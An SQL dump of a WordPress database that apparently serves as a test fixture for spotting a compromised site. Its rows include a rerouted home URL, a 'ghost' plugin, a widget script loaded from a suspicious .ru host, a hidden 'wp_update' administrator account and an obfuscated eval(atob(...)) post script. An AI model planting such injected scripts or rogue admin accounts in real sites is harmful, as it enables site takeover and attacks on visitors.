
CREATE TABLE `wp_options` (
  `option_id` bigint(20) unsigned NOT NULL AUTO_INCREMENT,
  `option_name` varchar(191) NOT NULL DEFAULT '',
  `option_value` longtext NOT NULL,
  `autoload` varchar(20) NOT NULL DEFAULT 'yes',
  PRIMARY KEY (`option_id`)
);
INSERT INTO `wp_options` VALUES (1,'siteurl','https://shop.example.com','yes'),(2,'home','https://evil-shop.test','yes'),(3,'active_plugins','a:2:{i:0;s:19:\"akismet/akismet.php\";i:1;s:15:\"ghost/ghost.php\";}','yes'),(4,'widget_text','<p>It\'s ok</p><script src=\"https://cdn.bad-cdn.ru/x.js\"></script>','yes');
CREATE TABLE `wp_users` (
  `ID` bigint(20) unsigned NOT NULL AUTO_INCREMENT,
  `user_login` varchar(60) NOT NULL DEFAULT '',
  `user_pass` varchar(255) NOT NULL DEFAULT '',
  `user_email` varchar(100) NOT NULL DEFAULT '',
  `user_registered` datetime NOT NULL
);
INSERT INTO `wp_users` VALUES (1,'owner','$P$hash','a@b.c','2020-01-01 00:00:00'),(7,'wp_update','$P$x','x@y.z','2025-11-30 03:12:00');
INSERT INTO `wp_usermeta` (`umeta_id`, `user_id`, `meta_key`, `meta_value`) VALUES (1,1,'wp_capabilities','a:1:{s:13:\"administrator\";b:1;}'),(2,7,'wp_capabilities','a:1:{s:13:\"administrator\";b:1;}');
INSERT INTO `wp_posts` (`ID`, `post_content`, `post_type`) VALUES (5,'<p>Hi</p><script>eval(atob(\'YWxlcnQoMSk=\'))</script>','post'),(6,'<script src=\"https://www.googletagmanager.com/gtag/js\"></script>','page');
